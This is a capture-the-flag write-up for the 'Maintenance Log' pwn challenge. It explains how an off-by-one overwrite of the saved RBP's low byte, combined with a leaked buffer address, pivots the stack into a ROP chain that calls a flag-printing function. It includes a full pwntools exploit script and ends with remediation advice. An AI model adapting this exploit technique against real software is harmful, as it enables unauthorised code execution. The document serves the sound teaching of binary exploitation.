---
title: "CSSCTF 2026: Maintenance Log (Pwn)"
description: "An off-by-one on the saved RBP turned into a stack pivot."
date: 2026-10-22 11:30:00 +0000
categories: [Writeups, CSSCTF 2026]
hidden: true
tags: [ctf, cssctf, pwn, off-by-one, stack-pivot, ret2win]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [CSSCTF 2026](https://ctf.cybersecurity.sydney/) |
| **Category** | Pwn / Binary exploitation |
| **Difficulty** | Easy-Medium |
| **Connection** | `nc 34.116.80.78 7312` |
| **Files** | `sector01_handout.zip` |
| **Flag** | not kept (read from the remote server) |
| **Solved By** | **5KY11D01** |

---

![Maintenance Log: overview](/assets/img/posts/cssctf/cssctf-maintenance-log-01-brief.svg){: .shadow .rounded-10 }


## 1. Challenge overview

We are given a file `sector01_handout.zip` holding:

```
public/
├── chall          # Binaire ELF 64-bit
├── Dockerfile
└── flag.txt       # Flag factice (CSSCTF{definetely_not_flag})
```

The remote service listens on `34.116.80.78:7312`.

The Dockerfile shows that the binary is launched through `socat` under an unprivileged user (`ctf`).

---

## 2. Binary analysis

### 2.1 General information

```bash
$ file chall
chall: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, stripped

$ checksec --file=chall
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH	Symbols		FORTIFY
Partial RELRO   Canary found      NX enabled    No PIE          No RPATH   No RUNPATH  No Symbols	No
```

**Important points:**
- **No PIE**: code addresses are fixed
- **NX**: no shellcode execution on the stack
- **Canary** present, but **only** in some functions
- **Partial RELRO**
- **Stripped** binary

### 2.2 Interesting strings

```bash
$ strings chall | grep -E 'flag|Access|token|Report|Tagging|Sector'
[+] Access Granted! Here is your flag:
flag.txt
[-] flag.txt missing on server.
[-] Authentication token mismatch.
Tagging operator:
[*] Report buffer allocated at: %p
Enter report summary:
[*] Processing report...
=== Sector 01: Maintenance Log Terminal ===
[*] Log finalized. Exiting.
```

We clearly see a "win" function that reads and prints the flag if two authentication tokens are correct.

### 2.3 Function analysis

#### Function `main` (`0x401419`)

```c
void main() {
    setup();                          // setvbuf sur stdin/stdout/stderr
    puts("=== Sector 01: Maintenance Log Terminal ===");
    report();                         // fonction vulnérable
    puts("[*] Log finalized. Exiting.");
}
```

#### Function `report` (`0x40139a`)

```c
void report() {
    char buf[0x50];
    memset(buf, 0, 0x50);

    printf("[*] Report buffer allocated at: %p\n", buf);  // LEAK
    printf("Enter report summary: ");
    read(0, buf, 0x50);               // lecture exacte, pas d’overflow

    tagging();                        // appelle la fonction vulnérable

    puts("[*] Processing report...");
}
```

**Key points:**
- Buffer of **0x50** bytes
- **Leak** of the buffer address via `%p`
- exact `read`: no overflow here
- **No canary** in this function

#### Function `tagging` (`0x401348`)

```c
void tagging() {
    char buf[0x20];
    memset(buf, 0, 0x20);

    printf("Tagging operator: ");
    size_t size = 0x21;
    read(0, buf, size);               // OFF-BY-ONE !
}
```

**Vulnerability:**
- Buffer of **0x20** bytes
- `read(0, buf, 0x21)`: **off-by-one**
- The extra byte overwrites the **LSB of the saved RBP**
- **No canary** in this function

#### Function `win` (`0x401268`)

```c
void win(int a, int b) {
    if (a != 0xdeadbeef || b != 0xcafebabe) {
        puts("[-] Authentication token mismatch.");
        return;
    }

    puts("[+] Access Granted! Here is your flag:");
    FILE *f = fopen("flag.txt", "r");
    if (!f) {
        puts("[-] flag.txt missing on server.");
        exit(1);
    }

    char flag[0x40];
    fgets(flag, 0x40, f);
    puts(flag);
    fclose(f);
    exit(0);
}
```

To call `win` correctly, you need:
- `edi = 0xdeadbeef`
- `esi = 0xcafebabe`

---

## 3. Vulnerability analysis

### 3.1 Stack layout in `tagging`

```
Haute adresse
+------------------+
|  ret addr        |   rbp+8
+------------------+
|  saved RBP       |   rbp     (RBP de report)
+------------------+
|  ...             |
|  buf[0x20]       |   rbp-0x20
+------------------+
Basse adresse
```

The `read(0, buf, 0x21)` writes:
- 0x20 bytes into `buf`
- **1 byte** into the **LSB of the saved RBP**

### 3.2 Consequence of the off-by-one

When `tagging` does `leave ; ret`:
1. `mov rsp, rbp`
2. `pop rbp`: **report's RBP** is modified (only the LSB changes)
3. `ret`: returns normally into `report`

Then, in `report`:

```asm
leave          ; mov rsp, rbp  (rbp = valeur modifiée)
               ; pop rbp
ret            ; saute vers l’adresse contrôlée
```

By controlling the LSB of report's RBP, we can make `rsp` point **inside our buffer** (whose address we leaked).

This is a **stack pivot** via partial RBP overwrite.

---

## 4. Exploitation strategy

### 4.1 Goal

1. Recover the leak of the `report` buffer
2. Build a payload in that buffer holding:
   - A fake saved RBP
   - A ROP chain
3. Overwrite the LSB of the RBP to point to our fake frame
4. On report's `leave ; ret`, we pivot to our ROP
5. The ROP sets `rdi` and `rsi` then calls `win`

### 4.2 Available gadgets (No PIE)

```
0x40124d : pop rdi ; ret
0x40124f : pop rsi ; ret
0x401268 : win
```

### 4.3 Building the payload

We choose to make the new RBP point to `leak + 0x20`:

```
Offset dans le buffer report :
0x00 ~ 0x1f : padding ("A"*0x20)
0x20        : fake saved RBP (8 octets, n’importe quoi)
0x28        : pop rdi ; ret
0x30        : 0xdeadbeef
0x38        : pop rsi ; ret
0x40        : 0xcafebabe
0x48        : win
```

The LSB to send in `tagging` is simply `(leak + 0x20) & 0xff`.

---

## 5. Final exploit

```python
#!/usr/bin/env python3
from pwn import *

HOST = "34.116.80.78"
PORT = 7312

def exploit():
    io = remote(HOST, PORT)

    # 1. Leak de l'adresse du buffer
    io.recvuntil(b"allocated at: ")
    leak = int(io.recvline().strip(), 16)
    log.success(f"Buffer leak = {hex(leak)}")

    # 2. Calcul du LSB pour le pivot
    target = leak + 0x20
    lsb = target & 0xff
    log.info(f"Target RBP = {hex(target)} | LSB = {hex(lsb)}")

    # 3. Construction de la ROP
    rop  = p64(0x40124d)        # pop rdi ; ret
    rop += p64(0xdeadbeef)
    rop += p64(0x40124f)        # pop rsi ; ret
    rop += p64(0xcafebabe)
    rop += p64(0x401268)        # win

    # 4. Payload du premier read (report)
    payload  = b"A" * 0x20
    payload += p64(0)           # fake saved RBP
    payload += rop
    payload  = payload.ljust(0x50, b"B")

    io.recvuntil(b"summary: ")
    io.send(payload)

    # 5. Off-by-one (tagging)
    io.recvuntil(b"operator: ")
    io.send(b"C" * 0x20 + bytes([lsb]))

    # 6. Récupération du flag
    print(io.recvall(timeout=3).decode(errors="ignore"))
    io.close()

if __name__ == "__main__":
    exploit()
```

### Execution

```bash
$ python3 exploit.py
[+] Opening connection to 34.116.80.78 on port 7312: Done
[+] Buffer leak = 0x7ffdxxxxxxxxxxxx
[*] Target RBP = 0x7ffdxxxxxxxxxxxx | LSB = 0xx
[+] Access Granted! Here is your flag:
CSSCTF{...}
```

---

## 6. Important technical points

### 6.1 Why is the LSB enough?

report's original RBP is `leak + 0x50`.
By modifying only the LSB, we stay in the same memory page (the top 56 bits stay identical). So we can point anywhere in the 256 bytes around the original address, which includes our whole buffer.

### 6.2 Stack alignment

On report's `leave ; ret`:
- `rsp` becomes `target` (aligned or not depending on the leak)
- After `pop rbp ; ret`, `rsp` is at `target + 0x10`

Depending on the parity of the leak, 16-byte alignment may be incorrect for the System V ABI.
In practice, the `win` function does not use aligned SSE/AVX instructions, so alignment is not critical here.

### 6.3 No canary in the critical functions

Canaries are present only in:
- `main`
- the setup function
- `win`

The two functions we control (`report` and `tagging`) have **none**, which makes the off-by-one exploitable without a canary bypass.

---

## 7. Exploitation chain summary

```
1. Leak de l’adresse du buffer report          (printf %p)
2. Construction d’un faux frame + ROP dans ce buffer
3. Off-by-one dans tagging  partial overwrite du RBP de report
4. leave ; ret de report  stack pivot
5. ROP : pop rdi / pop rsi / win
6. win lit et affiche le flag
```

---

## 8. Flag

```
CSSCTF{...}    flag récupéré sur le serveur distant
```

## The logic behind the challenge

The flaw is an off-by-one in the `tagging` function: a `read` of one extra byte overwrites the LSB of the saved RBP. Because this function and `report` have no canary and the binary is No PIE, that single byte is enough to hijack execution.

The path to the flag: leak the address of report's buffer via `%p`, write a fake frame and a ROP chain into that buffer, then, by changing the LSB of the RBP, pivot the stack into our buffer on the `leave ; ret`. The ROP sets `rdi = 0xdeadbeef` and `rsi = 0xcafebabe` then calls `win`, which reads and prints the flag.

## Hardening and remediation

The fix is direct: remove the off-by-one by reading at most the buffer size (`read(0, buf, 0x20)` instead of `0x21`). As defense in depth, compile with every protection enabled: stack canaries on all functions, full PIE and Full RELRO, so that a single overflowed byte is no longer enough to take control of the flow and addresses are not fixed.

## Phase summary

1. **Recon**: extract the handout, note the remote service and the protections (No PIE, NX, partial canary).
2. **Reverse**: analyse `main`, `report`, `tagging` and `win`, spot the `%p` leak and the off-by-one.
3. **Analysis**: understand the LSB-of-RBP overwrite and the stack pivot.
4. **Exploitation**: build the ROP (`rdi`, `rsi`, `win`) in the leaked buffer.
5. **Flag**: trigger `win` on the remote service and recover the flag.


![Maintenance Log: exploit run](/assets/img/posts/cssctf/cssctf-maintenance-log-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
